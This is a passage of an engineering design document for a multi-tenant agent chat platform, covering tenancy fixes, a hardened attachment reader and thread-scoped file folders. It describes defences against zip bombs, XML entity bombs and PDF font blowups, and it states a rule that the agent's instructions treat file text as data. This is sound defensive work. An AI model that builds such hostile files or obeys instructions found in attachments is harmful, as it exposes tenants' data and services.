The hermetic cases of `tests/unit/test_run_control_tenant.py` fence the
verdict: own, foreign, no mark, a mark of an older head, and unknown. They
also fence the binding of items 5 and 6, the second verdict of item 3, and
the marks of items 2 and 8.

**The other read doors (task 4838).** These read the stream or the run
state of a thread, and none leaks another org's run:

- The repeat of a send (`_send_once_answer`) replays only when the
  send-once key of the caller's org and member names the run that the
  stream holds.
- `GET /chat/active-sessions` and its step read the caller's own
  `cc:<org>:liveruns`.
- The room stream (`routes/rooms.py`) reads `cc:<org>:room:<thread>` of the
  session's org.
- `GET /agent/run/{run_id}/status` reads `audit_event` under RLS.

**Not in this slice.**

- Task 4348 slice 2b moves the relay keys (`cc:stream`, `cc:active`,
  `cc:runactor` and the rest) under the tenant prefix. Then the org mark of
  task 4838 can go.
- `/copilot/chat` (`gateway/main.py`) has no room check, so the guard has
  no room to read. It starts `run_detached` on a thread id from the
  request. With no Redis, the start-time guard of `start_detached` fails
  open, and the start cancels a local task of the same thread.
- A race in `start_detached`. It calls `mark_active` before
  `register_live_run` and `record_instance_run`. In that short window a
  live run has no record and no index entry, so the verdict is `foreign`.
  A Stop of the member's own run then answers `cancelled: false`, or 404
  on a thread with no row. This slice does not change the order.

### 21.20 A new chat's first run is not a chat of another org (task 5635)

**AGENT-SAFE.** Rung 0, HIGH tier (tenancy). No flag: it is a fix.

**The defect.** On production, the first `POST /agent/run/stream` of a new
chat answered 403. The log line was `rooms.session_of_another_tenant`. The
browser sends `POST /chat/sessions` and does not wait
(`lib/sessions.ts` `_syncSessionToDb`), so the run races the create.

The create holds the advisory lock `'chat_new:' || id` and inserts the row at
the end of its transaction (`routes/chat.py` `_open_new_session_locked`).
Under READ COMMITTED, the bound read of `_load_room` found no row. Then the
create committed. Then `chat_session_exists` took a new snapshot and saw the
row. So the room resolve answered "another tenant" for the member's own
chat. A NULL from `chat_session_exists` gave the same 403.

**The rule.**

1. When the bound read finds no row, `_load_room` takes the same advisory
   lock, with the same 10 s wait. The lock waits for a create in flight to
   commit. Then `_load_room` reads the row again.
2. Only when the row is still absent does it ask
   `rooms.session_exists_anywhere`. True gives `_ELSEWHERE` and a 403. The
   403 says nothing about the other org. False is the caller's new thread.
3. NULL raises `SessionExistenceUnknown`. A lock wait that runs out raises
   too. Both answer `_undecidable()`: 503 with `Retry-After: 2` and
   `X-Refusal: room_check`.
4. `RoomAccess.refusal_headers` holds the hint and the marker. The two run
   doors of `routes/agent.py` and the save, edit and continue routes of
   `routes/chat.py` pass them. A 403 has neither.
4a. The chat keys a room refusal on the marker, never on `Retry-After`.
   Caddy's deploy page and the `db_busy` 503 also send `Retry-After`, and
   they stay an app update. `roomCheckRetryAfter` in `runErrors.ts` reads
   each chat answer. The Next proxies of `/api/agent/chat` and of
   `/messages` pass the marker on.
4b. The save line stops only for a refusal that shows a row with Retry. A
   403 that names the member's role shows no row, so it does not stop it.
5. `session_exists_elsewhere` keeps its bool for the write helpers
   (`_refuse_if_elsewhere`). There, NULL still counts as "elsewhere".

**Fence (R7).** The R8 cases are in `tests/unit/test_chat_new_race_r8.py`,
and the hermetic cases are in `tests/unit/test_chat_new_race.py`. On the old
code, each of the two race cases fails. The first gets `_ELSEWHERE`, and the second
never waits on the lock.

    eval "$(bash scripts/dev_db.sh --export)"
    uv run pytest tests/unit/test_chat_new_race_r8.py tests/unit/test_chat_new_race.py tests/unit/test_chat_write_under_rls.py

**Not in this slice.** `GET /chat/sessions/{id}/messages` still returns
`[]` when the room resolve fails. The routes of `chat_brief.py`,
`chat_reminder.py`, `workspace.py` and `rooms.py` send no `Retry-After` on
their 503. `POST /agent/respond-input` still answers 403 on any refusal.

## 22. Chat attachments, read on the platform (H-229)

**Status: BUILT 2026-10-04.** HANDOFF H-229. D85 (`maf_coding_engine.md`
§7.9). The audit read the code at `main` `0711c8b3`.

**Cap raised to 50 MB, task 7362 (CHAT-50MB), 2026-12-30.** One chat file
holds 50 MB: the upload, a file that a tool saves into the chat, and the read.
Above 25 MB the read takes the large path of task 6227, with no OCR. One large
read runs at a time, for the chat and for mail. Fence:
`tests/unit/test_chat_file_cap.py`.

### 22.1 The answer

D85 took `code_task` from every shared agent on 2026-10-03. On 2026-10-02
and 2026-10-03, the projects-assistant of a customer org used `code_task` on
the production host to read a member's `.docx`. D85 stopped that flow.

`read_attachment` gives the flow back, and no code runs. The tool parses the
file in the gateway process and returns its text. projects-assistant holds
it in its `tool_scope`.

### 22.2 What was already there

- The rail draws the shared `AgentChat`. Its paperclip is
  `FileUploadButton`, which posts to `POST /api/agent/workspace/{sid}/upload`.
  The Next route sends the files to the gateway route of the same name.
- The gateway route wrote each file to `inputs/` of the session's workspace.
  For projects-assistant, that workspace is the tenant dir of §21.15. Every
  member of the org shares that dir. So one member's upload lay in a folder
  that each session of the agent could read. That is a gap in D12.
- The browser tells the agent about a file in the next message: "📎 Uploaded
  … You can read them with the read_file tool". No `read_file` tool exists.
  So the agent read the file through `code_task`.

### 22.3 What H-229 builds

1. **One path rule.** `acb_skills.agent_paths.upload_dir_rel(instance,
   thread_id)` gives `inputs/<thread slug>/` in a tenant dir. Every other
   workspace keeps `inputs/`. The thread slug is `thread_slug(thread_id)`,
   the ONE slug function. WS-43d builds `outputs/<thread slug>/` on it
   (`thread_outputs_rel`, `maf_coding_engine.md` §16.3). The upload route
   writes there, and the tool reads there.
2. **One tool.** `acb_skills.attachment_tools.read_attachment(name,
   offset=0)`. The run's artifact context gives the workspace and the
   thread. The model gives a file name only.
3. **One parser module.** `acb_skills.attachment_text` reads `.docx`,
   `.pdf`, `.txt`, `.md` and `.csv`. The standard library reads a `.docx`
   as a zip of XML. `pypdf` reads a PDF.
4. **The agent.** The `tool_scope` of projects-assistant names
   `read_attachment`. The Files section of `instructions.md` tells the
   model to use it. The new skill family `attachments` holds the tool, and
   `tool_annotations` marks it read-only.
5. **One dependency.** `acb-skills` adds `pypdf>=6.19`, which is pure
   Python. `uv.lock` adds `pypdf` and no other package. A `.docx` needs no
   new package.

### 22.4 Rules

1. **No code runs.** The tool parses bytes. Since task 6072 the parse runs in
   one confined child for each read (`one_assistant_context.md` §4.1.3). The
   one subprocess in `pypdf` runs `jbig2dec` for a JBIG2 stream. Each parse
   sets `jbig2dec_binary=None`, so that path is off.
2. **The caps.** A chat file has at most 50 MB, the upload cap (task 7362).
   A file above 25 MB reads in the large child, from a temp copy. A `.docx` reads
   one part, the main document, and at most 20 MB of it once unpacked. A
   PDF reads at most 1,000 pages (CAPS-4, task 5431, raised it from 100).
   The 2,000,000 characters of the text and the deadline still stop a read.
   One PDF stream unpacks to at most 1 MB, and
   one page enters a form XObject at most 100 times. A text file keeps
   5,000 lines. One call returns 40,000 characters, and a longer file gives
   the offset of the next page.
3. **A deadline that stops a parse in the middle** (fix round 1). A parse
   stops itself after 20 seconds. A PDF checks it before each operator,
   through pypdf's `visitor_operand_before`, also inside a page. pypdf parses
   a whole stream before the hook runs, so a stop comes at most one stream
   parse late: about 0.6 s at the 1 MB cap, and 0.81 s at most in the
   measured cases. Rule 3d bounds the font setup that runs before the first
   operator. A Word part checks the deadline between 64 KB chunks and every
   1,024 elements. The proof is a real slow page, the reviewer's one-page PDF
   (`test_a_slow_single_page_pdf_stops_at_the_deadline`).
3a. **Why not a child process.** Task 6072 (2026-12-11) reversed this rule: a
   time limit bounds no memory. `one_assistant_context.md` §4.1.3 is the rule
   now. The old reason was this. A child process with a hard kill was the
   other choice. The in-thread hook bounds the time, so the parse stays in
   the process, and the "no process" rule and its trap test hold as they are.
3b. **A Word part is UTF-8, and has no DTD** (fix round 1). A UTF-16 part
   once hid its DTD from a byte search, and its entities grew to about 2 GB.
   Now the tool refuses a part with another encoding before the parse. The
   parser (`pyexpat`) decodes the part as UTF-8, and it refuses a DTD and an
   entity declaration at the first event. `_rels/.rels` goes through the
   same parser. The parse keeps no tree, and each element costs O(1).
3c. **A Word part has a depth cap and an element cap** (fix round 1). expat
   keeps one entry for each open element. So 2.4 million nested empty
   elements, 17 MB of XML under the part cap, once peaked at 343 MB. Now the
   parser refuses a part with more than 256 open elements, or with more
   than 1,000,000 elements. That part now peaks at about two copies of its
   XML.
3d. **The font setup of a PDF page has caps** (fix round 2). pypdf builds
   every font entry of a page, and of each form it enters, before the first
   operator. The deadline hook does not run there, and pypdf parses each
   entry's ToUnicode CMap again, with no cache. So 1,000 entries that share
   one 285 KB CMap once ran 92 s past a 3 s deadline. Before each page the
   tool walks the page's resources and those of every form it can reach,
   and refuses the file when one dictionary has more than 64 font entries,
   or more than 2 MB of font program bytes. A shared CMap counts once for
   each entry, as pypdf parses it.
   - Why 64: real pages hold 2 to 40 fonts (LaTeX math about 25, office
     documents about 10). 64 entries that share one font with 65,000
     widths take 0.95 s, inside pypdf's own cap of 100,000 widths.
   - Why 2 MB: pypdf parses a CMap at about 3 MB/s (285 KB in 0.094 s), so
     the font setup of one dictionary takes under 1 s.
3e. **A stop inside a form on the last page** (fix round 2). pypdf drops the
   error that the deadline raises inside a form. With no page operator after
   the form, the page ends with no error. So the deadline keeps a flag, and
   the loop reads it after every page, the last one too. With fewer than 200
   characters read, the tool refuses the file. With more, the text comes back
   marked `stopped`.
3f. **The parses never use the shared thread pool** (fix round 2). A parse
   past its deadline keeps its thread. So the parses run on a pool of two
   threads of their own, and the file reads on another small pool, never on
   the gateway's default pool, which every `asyncio.to_thread` of every org
   uses. A parse holds its slot until its worker really ends. The tool waits
   2 seconds past the deadline and then answers, but the slot stays held. So
   at most two parse threads ever live, and a third call gets "Another file
   is being read now" at once.
4. **A zip bomb costs no more than the cap.** A part that declares more
   than 20 MB is refused before it is opened. A part that hides its size
   unpacks no more than the read asks for, which is the cap plus one byte.
5. **A clean refusal.** Each failure gives one sentence for the member. No
   parser exception reaches the model.
6. **This chat only (D12).** The tool keeps only the last part of the
   name. So a path into another thread's folder, or a `..` climb, reads
   this thread's folder.
7. **The safe opener.** The tool opens each file and lists each folder
   through `acb_skills.safe_open`, the one opener of a dir that a sandbox
   may mount (`maf_coding_engine.md` §7.5 rule B). A link at any depth, also
   one that appears during the call, reads as absent. So does a file that
   is not a regular file. The upload route writes through the same opener.
8. **A covered run** (WS-43d). When `covers()` is true for the run, the
   read holds the broker's dir lock, `host_dir()`, as the sandbox file tools
   do. So no exec of a container runs during the read. The parse runs after
   the tool releases the lock. The tool is not in `WITHHELD_HOST_TOOLS`, so
   a covered run keeps it.
9. **No marker.** A container can rewrite the `.cc-instance` marker of the
   dir that it mounts. So the tool takes the store key from the run's
   artifact context. The upload route tells a tenant dir from its path and
   the caller's tenant, as `_own_thread_slug` does. The route refuses a
   thread id that names no folder with 400, and it writes no file.
10. **An older upload.** A file in the flat `inputs/` reads only when the
    blob history shows that this session uploaded those bytes. The row must
    say `create`, `user`, this `session_id` and the same sha256.
11. **The text is data.** The tool output says so, and the instructions
    say so.
12. **A bounded load.** At most two parses run at a time in the process,
    each on the tool's own pool (rule 3f). A third call gets "Another file is
    being read now".

### 22.5 Acceptance

Each item has a test in `tests/unit/test_read_attachment.py`.

1. A real `.docx`, a real PDF, `.txt`, `.md` and `.csv` give their text.
2. A file over the cap, a zip bomb, a DTD in a Word part, a password PDF
   and a malformed PDF each get a clean refusal.
3. A trap on every process call stays empty for every kind. A JBIG2 page
   reaches `jbig2dec` in plain `pypdf`, and never through the tool.
4. A colleague's upload in the same org is refused, also through a path or
   a `..` climb. The R8 test uploads through the real route as one member,
   and reads as another member of the same org.
5. An older flat upload reads only in its own thread, on the real store
   as the NOBYPASSRLS app role.
6. The real request body of projects-assistant carries `read_attachment`
   and no shell tool. The tool result in the next request carries the text.
7. The golden trajectory `evals/trajectories/test_attachment_scope_trajectory.py`
   locks the thread rule offline.
8. A covered run, through the real executor with `covers()` true, reads its
   own attachment while it holds the dir lock. A path into a colleague's
   thread folder reads nothing. `WithholdHostTools` and `RefuseHostTools`
   keep the tool.
9. A rewritten marker moves no upload out of its thread, and opens no flat
   file for the tool. A thread id that names no folder gets 400 (R8).
10. Fix round 1. The reviewer's one-page PDF stops within 2 seconds of a
    1-second deadline, and its slot is free afterwards. A parse that runs
    on loses its slot at the deadline. The tool refuses entity bombs in
    UTF-8, UTF-16 with and without a BOM, and UTF-32 in under 1 second,
    under 8 MB. It refuses a part that is not UTF-8, and a DTD in
    `_rels/.rels`. It refuses 30,000 nested paragraphs in under 1 second. A
    clip in the last PDF page, or in a Word paragraph, sets `stopped`.
11. The verifier's shapes. A part of 2.4 million nested empty elements, and
    a flat part of 4.5 million empty elements, are refused under 48 MB of
    peak memory. The UTF-16 internal entity "INJECTED BY DTD" never reaches
    the text, also through the tool. With the UTF-8 check taken away, the
    parser still refuses it.
12. Fix round 2. The tool refuses a page with 100 font entries, and the
    reviewer's file of 40 entries that share one 285 KB CMap, within half a
    second of a 1-second deadline. The tool refuses the same entries inside
    a form. A stop that pypdf drops inside the last form is refused, and
    after real text it comes back marked `stopped`. Two runaway parses hold
    both slots, a third call is refused at once, and the default pool runs
    no job of the tool.

### 22.6 Mutations

Each mutation below turns at least one test red.

| Mutation | Tests that fail |
|---|---|
| a table row is dropped | 1 |
| no size cap in `extract_text` | 1 |
| no size check before the tool reads | 1 |
| no declared-size check in a `.docx` | 1 |
| an unbounded read of the main part | 1 |
| a pypdf error escapes | 3 |
| the parser takes a DTD | 1 |
| no thread folder in a tenant dir | 3 |
| the name keeps its path | 1 |
| the history ignores the session | 2 |
| `jbig2dec` stays on | 1 |
| a parse starts a process | 3 |
| the scope loses the tool | 2 |
| D85 counts it as a shell tool | 2 |
| no parse slot | 1 |
| a covered run takes no dir lock | 1 |
| a plain open in place of the safe opener | 1 |
| WS-43d withholds `read_attachment` | 2 |
| the tool reads the marker | 1 |
| the upload route reads the marker | 1 |
| the upload route writes the flat `inputs/` | 2 |
| an odd thread id falls back to `inputs/` | 1 |
| fix round 1: the PDF page has no deadline visitor | 1 |
| fix round 1: pypdf's own cap of 5,000 form entries | 1 |
| fix round 1: the old 8 MB stream cap | 1 |
| fix round 1: no UTF-8 check | 3 |
| fix round 1: any encoding, a DTD and no UTF-8 check | 4 |
| fix round 1: the package relationships skip the safe parser | 1 |
| fix round 1: no depth cap | 2 |
| fix round 1: no element cap | 1 |
| fix round 1: the parser takes a DTD and the declared encoding | 1 |
| fix round 1: all three Word guards gone | 6 |
| fix round 1: no deadline inside a chunk | 1 |
| fix round 1: a PDF cut in its last page reads as whole | 1 |
| fix round 1: a cut Word paragraph reads as whole | 1 |
| fix round 1: the instructions say there is no file tool | 1 |
| fix round 2: the parse runs on the default pool | 2 |
| fix round 2: the reads run on the default pool | 1 |
| fix round 2: the slot frees at the timeout | 1 |
| fix round 2: no font entry cap | 1 |
| fix round 2: no font byte budget | 1 |
| fix round 2: the font walk skips forms | 1 |
| fix round 2: no font walk at all | 2 |
| fix round 2: no check of the deadline flag after a page | 1 |
| fix round 2: a page that the deadline cut reads as whole | 1 |

Two mutations stay green, each because a newer guard covers the same
case:

- The deadline check between two PDF pages is a second layer, because the
  visitor checks first. The visitor mutation stands for it.
- The quadratic close of a paragraph is harmless now. The depth cap and
  the paragraph cap bound the open paragraphs, so the depth-cap mutation
  stands for it. The close stays O(1).

Fix round 2 changed one rule, so one fix-round-1 mutation is gone: "the
slot frees only when the worker ends" is now the rule, and "the slot frees
at the timeout" is the mutation that turns red.

`_docx_text` reads the whole zip central directory before it checks
`MAX_ZIP_ENTRIES`. The file cap bounds that read, 50 MB for a chat file since
task 7362, so it stays.

### 22.7 What H-229 does not do

- It reads no `.xlsx`. HANDOFF H-235 carries it.
- A `.docx` read covers the main body, its tables included. It does not read
  the headers, the footers, the footnotes or the comments.
- A scanned PDF has no text layer, so it reads as pages with no text. The
  tool runs no OCR. Since 2026-12-11 it does: OCR is on by default
  (`one_assistant_context.md` §4.1, task 6040).
- ✅ H-227 closed this gap on 2026-10-04 (§22.9). Before it, only this tool
  kept to the thread folder of `inputs/`. The workspace routes, the sandbox
  file store and the container mount reached the `inputs/` folder of another
  thread.
- The browser message still names `read_file`. The instructions name the
  right tool.
- A team agent keeps the flat `inputs/`.

### 22.8 Verification

```bash
eval "$(bash scripts/dev_db.sh --export)"
uv run pytest tests/unit/test_read_attachment.py \
  tests/unit/test_h201_tenant_workdirs.py \
  tests/unit/test_projects_sandbox_tools.py \
  evals/trajectories/test_attachment_scope_trajectory.py -q -rs
```

The `-rs` output must show no skip, except the Windows-only skips of the
sandbox suite.

### 22.9 H-227 — the uploads and the documents of one thread

**Status: BUILT 2026-10-04. Fix round 4 (HANDOFF H-242, task 689) built
2026-11-22, in review.** HANDOFF H-227. It is a prerequisite of the owner
flip WS-43w (`maf_coding_engine.md` §16.3).

**The gap.** Every session of projects-assistant in one organization opens
the same tenant dir (§21.15). After H-229, two gaps in D12 stayed open.

1. `write_artifact` put an S8 document in the shared `outputs/`. So any
   member of the organization could list and open it from a session of
   their own.
2. An upload went to `inputs/<thread slug>/` (§22.3). But the workspace
   routes, `TenantFileStore` and the container still reached the upload
   folder of another thread.

**What H-227 builds.**

1. **One slug rule, one folder rule.** `agent_paths.thread_slug` names both
   folders of a thread, through `thread_outputs_rel` and the new
   `thread_inputs_rel`. `upload_dir_rel` builds on it. `is_other_thread_rel`
   now covers `inputs/` and `outputs/`. So each reader and writer that asks
   it refuses the upload folder of another thread too. `is_loose_rel` names
   a file in `inputs/` or `outputs/` but in no thread folder.
2. **The S8 documents.** In a tenant dir, `write_artifact` puts `outputs/x`
   in `outputs/<thread slug>/x` and `inputs/x` in `inputs/<thread slug>/x`
   (`thread_scoped_rel`). The card and the link name that path. A thread id
   that names no folder writes nothing. `share_artifact` reads a path the
   same way, and it shows no loose file.
3. **The routes.** The tree, file, history, PUT, DELETE and promote routes
   apply the rule to a session of a shared agent. They serve it only the two
   folders of its thread. The room check of today stays.
4. **The old links.** A loose file opens only for the session that wrote
   it (rule 2).
5. **The file store.** `TenantFileStore` maps `inputs/` to
   `inputs/<thread slug>/`, as it maps `outputs/`.
6. **The container.** The broker mounts `inputs/<thread slug>/` at
   `/workspace/inputs/`, read-only, over the shared `inputs/`.
7. **One filter.** `acb_memory.file_history` takes a `session_id`, so the
   routes read only the rows of the session.

**Rules.**

1. **The run or the path names the tenant dir.** `write_artifact` takes the
   store key `o:<org>` and the thread from the run. The routes tell a tenant
   dir from its path and the caller's tenant. Nothing reads the
   `.cc-instance` marker.
2. **The history rule of a loose file** (`workspace._session_wrote`). The
   session must have begun the path. Its row is the oldest row there that
   writes bytes. One of its rows must also name the sha256 of the bytes on
   disk. So ownership never moves to a second session (fix round 1). An
   upload, an edit and a document of the run all count. `read_attachment`
   keeps its narrower form of the rule, an upload only (§22.4 rule 10).
3. **Both store keys.** The routes read the tenant key `o:<org>` and the
   older `''` rows of the tenant (§21.15), in the caller's tenant.
4. **The fault-in checks first.** For a loose file, it checks the stored
   bytes before it writes them. A refused file never reaches the disk.
5. **One answer.** A loose file of another session, a new loose path and a
   folder of another thread all answer 404. So no answer tells a member
   which loose file exists.
6. **The history route.** A row of a loose file shows only to its writer,
   when that session began the path.
7. **A personal agent keeps its flat folders.** Its dir holds only the files
   of its member.
8. **A batch document belongs to the organization** (the supervisor's
   decision of 2026-10-04, which the owner may reverse). A batch run has no
   chat. Examples are a workflow node, a run with no thread, and a task that
   a member assigns to an agent. `write_artifact` in such a run writes the
   flat `outputs/`, as before H-227. Its history row has the actor `batch`.
   Only the executor marks a batch run (`batch_thread`). It does so when it
   mints the thread `<agent>:<run id>` itself, with no parent run bound. A
   thread id from a client never marks a batch run. Every member lists,
   opens and reads the history of such a file. Nobody changes, deletes or
   promotes it. A batch run never replaces an existing file. A name is
   free only when the disk and the history hold nothing there. One
   exclusive create takes it (fix round 2). The purge of a
   deleted chat never touches a batch row.
   A batch document from before H-227 has a row with the actor `agent` and
   the session `<agent>:<run id>`. That exact form is a batch row too (fix
   round 3). No new chat can take an id with a colon, so no chat can forge
   it.
9. **No thread folder in a chat, no document.** A chat run whose thread id
   names no folder writes nothing. The upload route and the broker have the
   same rule (§22.4 rule 9).

**Acceptance.** Each item has a test in `tests/unit/test_h227_thread_scope.py`.

1. Alice uploads through the real route, and her run writes a document
   through the real `write_artifact`. Bob is in the same organization, with
   his own session of the same agent. He cannot list, open, change, delete or
   promote either file, and he cannot read its history (R8). The fault-in
   restores nothing for him.
2. An old flat document opens for the session of Alice that wrote it. That
   is true for the tenant row and for the older `''` row. It opens for nobody
   else (R8). Other bytes at that path open for nobody.
3. An old flat upload opens and promotes only in its own thread (R8).
4. A rewritten `.cc-instance` marker does not switch the rule off (R8).
5. `write_artifact` writes into the thread folder, and the card and the link
   name that path. A thread id that names no folder writes nothing.
6. `share_artifact` shows only the folders of the chat.
7. `TenantFileStore` reads and lists only the uploads of its own thread.
8. The fake Docker mounts only the uploads of the thread, read-only. On the
   coding image, Bob's container sees none of Alice's uploads and no loose
   file (`sandbox_docker`).
9. A personal agent keeps its flat folders.

**Mutations.** Each mutation below turned at least one test red, on
2026-10-04.

| Mutation | Tests that fail |
|---|---|
| `is_other_thread_rel` checks `outputs/` only | 3 |
| `write_artifact` writes the flat `outputs/` again | 9 |
| `share_artifact` takes a path as it is again | 1 |
| `share_artifact` shows a loose file | 1 |
| `TenantFileStore` maps `inputs/` to the shared `inputs/` | 2 |
| the broker drops the upload cover | 2 |
| the upload cover is writable | 2 |
| the tree route drops the loose rule | 4 |
| the file route drops the loose rule | 4 |
| the fault-in writes before the history check | 2 |
| the history route drops the loose rule | 2 |
| the DELETE route drops the loose rule | 3 |
| the PUT route drops the loose rule | 3 |
| the promote route takes the upload of another thread | 1 |
| the promote route drops the loose rule | 1 |
| `_session_wrote` ignores the session | 1 |
| `_session_wrote` ignores the sha256 | 3 |
| `_session_history` reads the marker for the store key | 6 |
| `_session_history` drops the older `''` rows | 1 |
| the session filter of `file_history` names the wrong column | 4 |

**The other-thread rule, route by route.** Bob asks for
`inputs/<thread slug of Alice>/<name>` from his own session. The fence of
each route is `test_alices_upload_and_document_are_invisible_to_bob`, except
where the table names another test. Three routes have two layers, so a
mutation of one layer alone stays green. The table shows those too.

| Route or path | Mutation | Tests that fail |
|---|---|---|
| tree | the other-thread filter dropped | 1 |
| `GET .../file` | the other-thread check dropped | 1 |
| history | the row filter dropped | 1 |
| history | the path check dropped, and the row filter kept | 0, the row filter holds |
| history | both checks dropped | 1 |
| DELETE | the route check and `_apply_write_rules` dropped | 1 |
| DELETE | the route check dropped, and `refused_write` kept | 0, `refused_write` answers 404 |
| PUT | the route check and the thread rule of `refused_write` dropped | 1 |
| PUT | the route check dropped, and `refused_write` kept | 0, `refused_write` answers 404 |
| promote | the other-thread check dropped | 1 |
| `TenantFileStore` (`test_the_file_tools_see_only_this_threads_uploads`) | `inputs/` maps to the shared `inputs/` | 2 |
| the container (`test_a_projects_container_mounts_only_its_own_uploads_read_only`, `test_docker_a_thread_sees_only_its_own_uploads`) | the upload cover dropped, or made writable | 2 each |

**What H-227 does not do.**

- The files in the flat folders stay on disk. Nothing moves them into a
  thread folder, because a history row does not always name a thread.
- **A loose file with no history row opens for nobody.** Before H-227 the
  routes served such a file to every member of the organization. Now nobody
  lists or opens it. Who loses what: a document from before S15 had no row
  (§21.15), so its link answered 404 already. A file that a run wrote while
  the store was down, or a file that a member copied onto the disk, now
  shows to nobody. HANDOFF H-239 counts such files on production. Then the
  supervisor decides on an admin view.
- The history route reads the tenant key only, as before. So it does not
  show a row of the older `''` key.
- **Who loses what, a batch document** (corrected in fix round 3). On main,
  every member read a batch document in the flat `outputs/`. Fix rounds 1
  and 2 read its row, actor `agent` and session `<agent>:<run id>`, as the
  row of a chat. No chat had that id, so the document showed to nobody. The
  verifier found it. Now that exact form is a batch row (rule 8). So every
  member reads such a document again, and nobody changes it. A chat run's
  document from before H-227 opens only for its own chat, as before.

**Fix round 1 (the PR #616 review, 2026-10-04).**

1. **`save_note` and `recall_notes` keep to the thread (P1).** Before the
   fix, `save_note` on a colleague's loose file appended to it. Its history
   row named the caller's session and the new sha256. So the rule of the
   time gave the file to the caller, and took it from its owner. Now, in a
   tenant dir, both tools read `inputs/` and `outputs/` as this chat's own
   folders. `note_tools._notes_target` does it, over
   `write_artifact._thread_scoped`. Both tools refuse a loose file and the
   folder of another chat. `agent-data/NOTES.md` does not change (residual
   1).
2. **Ownership stays with the session that began the path (P1).** Rule 2
   above. A later write of another session makes it no owner. The file
   then opens for nobody.
3. **A planted link shows nothing (P3).** A directory share of
   `share_artifact` checks the resolved path, the path that the card shows.
   It skips a link outright. So a link that a covered run plants in its own
   folder shows no file of another chat.
4. **A deleted chat takes its files.** A client chooses the id of a chat
   session. `POST /chat/sessions` takes `id` from the body, and
   `sessions.ts` makes it. So after a delete, a member who knows the id can
   make a new session with it. The thread rule would then give that
   session the old files. So the delete route calls
   `workspace.purge_thread_files` before the row goes (fix round 2). The
   purge works in
   every tenant dir of the organization. It removes the two thread folders
   and the loose files that the chat began. It removes their rows in the
   blob store and in its history (`acb_memory.purge_files` and
   `session_paths`). It removes the other history rows of the chat under
   `inputs/` and `outputs/` too. So `read_attachment` reads none of its
   older uploads. A loose file that another session began stays, and its
   ownership does not move. The server still takes the id from the client.
5. **An assigned task's run keeps its document (P2).** The batch decision,
   rule 8, gives it a home: the flat `outputs/`, where each member reads it.
6. **The path of the upload message works in a covered run** (the
   verifier). The message and the cards name `inputs/<thread slug>/x`, and
   the model copies that path. `TenantFileStore` reads the own slug as the
   folder itself, and it refuses the slug of another thread. The broker
   mounts each folder a second time at its own slug. So a command reaches
   the file by that path too. The alias of the upload folder is read-only.
7. **An odd name form answers as absent** (the verifier). A case-insensitive
   file system read `INPUTS/<thread slug>/x` as the upload folder of that
   thread. Every session route now refuses a head `inputs` or `outputs` in
   any case but lower. It also refuses a name that ends in a dot or a space
   (`workspace._odd_name_form`).

**The mutations of fix round 1.** Each one turned at least one test of
`tests/unit/test_h227_thread_scope.py` red, on 2026-10-04.

| Mutation | Tests that fail |
|---|---|
| `save_note` takes a plain path again | 2 |
| `recall_notes` takes a plain path again | 1 |
| `_session_wrote` drops the first-writer check | 2 |
| the history route drops the owner check of a loose row | 1 |
| a directory share checks the link path and keeps links | 1 |
| the delete route skips the purge | 1 |
| the purge skips the loose files that the chat began | 1 |
| the purge leaves the thread folders on disk | 1 |
| the purge leaves the store rows of the thread folders | 1 |
| the purge leaves the other history rows of the chat | 1 |
| the store takes no own slug off a path | 2 |
| the store takes the slug of another thread off too | 2 |
| the broker drops the alias mounts | 2 |
| the alias of the upload folder is writable | 2 |
| a batch run writes the thread folder | 2 |
| a batch run may replace a file | 1 |
| the batch mark read from the shape of the thread id | 1 |
| a thread id from a client makes a batch run | 1 |
| a delegated run is a batch run | 1 |
| the routes drop the batch read rule | 1 |
| a batch document has an owner, so a member may change it | 1 |
| a batch row told by its actor alone | 1 |
| the history route hides the rows of a batch document | 1 |
| the purge reaches a batch row | 1 |
| no refusal of an odd name form | 1 |
| a trailing dot allowed | 1 |

**Fix round 2 (the second review, 2026-10-04).**

1. **A batch run takes a free name in one step.** A member's loose file can
   be missing on disk and kept in the store. So the batch run checks the
   history of a name and the disk. Then
   `safe_open.write_bytes(..., exclusive=True)` takes the name, so two batch
   runs never write one name (`write_artifact._take_batch_name`).
2. **The purge reads before it changes anything.** `session_paths` now
   raises on a database error. An empty history read of a path that the
   chat wrote raises too. So a failed read deletes no row and no file, and
   no ownership moves.
3. **The purge runs before the delete.** The route checks that the caller
   owns the chat (`chat._may_delete_session`, the predicate of
   `_delete_session`). Then it purges, and only then it deletes the row. A
   failed purge answers 503, the chat stays, and the member can try again.
   A second pass after the delete sweeps a file that a run wrote in
   between. That pass only logs.
4. **The empty dir of an alias mount** does not show in the Files tree,
   because the tree lists files only.

| Mutation | Tests that fail |
|---|---|
| a batch run checks no history before it takes a name | 2 |
| a batch run writes with no exclusive create | 2 |
| `session_paths` swallows its error | 1 |
| an empty history read goes on | 1 |
| a failed purge only logs | 1 |
| the row goes before the purge | 3 |

**Fix round 3 (the third review, 2026-10-05).**

1. **A new chat never inherits files** (the supervisor's decision). On
   main, the delete route removed the chat row and nothing else. So the
   files and rows of such a chat stayed, and a member who made a chat with
   the old id read them. Now every door that makes a new chat purges the id
   first (`chat.prepare_new_session`). A purge that fails answers 503, and
   no row is made. The doors are `POST /chat/sessions` when it inserts a row
   (not when it updates one), and the three run doors when the room lookup
   finds no row. So the step closes every leftover, old or future.
2. **No new chat can take a run's id.** The executor mints `<agent>:<run
   id>` for a run with no chat, and the card of its document shows the run
   id. Each door above refuses a new id with a colon (400,
   `chat.refuse_run_shaped_id`). Every client mints a chat id with
   `crypto.randomUUID()` (`lib/sessions.ts`), so no real id has a colon.
   The server mints `<agent>:<run id>` and `email-chat:...` itself, through
   none of these doors. An existing row keeps its id.
3. **An older batch document is the organization's again.** Rule 8 and the
   who-loses-what line above. `workspace._is_batch_row` and
   `blob_store._RUN_ROW` are the one rule in Python and in SQL. The tree and
   `session_paths` use it. The purge deletes each row at a path that the chat
   began, a batch row too. A new batch run cannot add such a row.
   `write_artifact._take_batch_name` skips each name that `_path_has_history`
   finds written. So this touches legacy rows only.
4. **The run doors with no stream check the room.** `POST /agent/run` and
   `/agent/run/async` took a client thread id with no room check. So a
   member who knew the id of another member's chat ran a shared agent in it
   and read its folders. They now refuse a caller who may not send in the
   room, as the stream door does (`agent._guard_run_thread`).
5. **The purge keeps a file that another session rewrote.** ⚠️ Fix round 4
   replaces this item: the purge now deletes such a file. Main let any
   session change a loose file. When the newest write of a loose file that
   the chat began is another session's, the purge keeps the file and its
   other rows. It deletes only the rows of the chat. Then the oldest
   remaining write is the first writer. When that session also wrote the
   bytes on disk, that session owns the file. It owns only bytes that it
